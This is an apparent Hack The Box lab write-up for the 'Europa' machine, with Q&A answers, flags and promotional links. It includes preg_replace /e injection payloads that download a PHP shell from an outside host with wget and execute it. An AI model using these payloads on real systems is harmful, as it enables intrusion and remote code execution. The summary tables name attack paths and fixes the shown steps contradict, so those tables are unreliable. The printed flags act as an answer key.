# ⚡ SecLabs Playbook: Europa

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Europa** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Europa` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | SQLi + LFI → RCE (log poisoning) |
| **Escalation Path** | SUID/cron en /opt |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | SQLi + LFI → RCE (log poisoning) |
| **04** | **Privilege Escalation** | SUID/cron en /opt |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many TCP ports are listening on Europa?

* **Observed Evidence / Output:** 3

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the admin-related subdomain of europacorp.htb?

* **Observed Evidence / Output:** admin-portal.europacorp.htb

![step_02.png](./images/step_02.png)

**The login form to the admin panel can be bypassed using what technique? Choose from "LDAP Injection", "SQL Injection", or "Command Injection".**

* **Observed Evidence / Output:** **SQL Injection**

![step_03.png](./images/step_03.png)

![step_04.png](./images/step_04.png)

**When submitting an HTTP POST request to `tools.php`, what parameter contains a regular expression (regex)?**

* **Observed Evidence / Output:** pattern

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What user is the website running as?

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

```jsx
 pattern=/^(.*)/e&ipaddress=system(`wget http://10.10.14.8/shell.php -P /tmp`);&text=test
 pattern=/^(.*)/e&ipaddress=system(`php -f /tmp/shell.php`);&text=test
```

> **Assessment Query / Target Milestone:** What user is the website running as?

* **Observed Evidence / Output:** www-data

**Submit the flag located in the john user's home directory.**

* **Observed Evidence / Output:** 5ee9167500b3893c6a195b0d4cf56354

![step_09.png](./images/step_09.png)

> **Assessment Query / Target Milestone:** What is the full path to the file that is executed as root every minute?

* **Observed Evidence / Output:** /var/www/cronjobs/clearlogs

![step_10.png](./images/step_10.png)

> **Assessment Query / Target Milestone:** What is the full path of the file that is executed by `clearlogs`?

* **Observed Evidence / Output:** /var/www/cmd/logcleared.sh

![step_11.png](./images/step_11.png)

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** f18582b5d14bb51d574b4bcf19ff3abd

![step_12.png](./images/step_12.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **SQLi + LFI → RCE (log poisoning)** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **SUID/cron en /opt** | Remove unrestricted sudo rules, strip SUID bits (`chmod u-s`), and mandate password re-authentication. | `sudo -l -U target_user 2>&1 | grep -E '(NOPASSWD|ALL)' || echo 'SECURE: No unauthorized sudo privileges'` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (SQLi + LFI → RCE (log poisoning)) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (SUID/cron en /opt) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
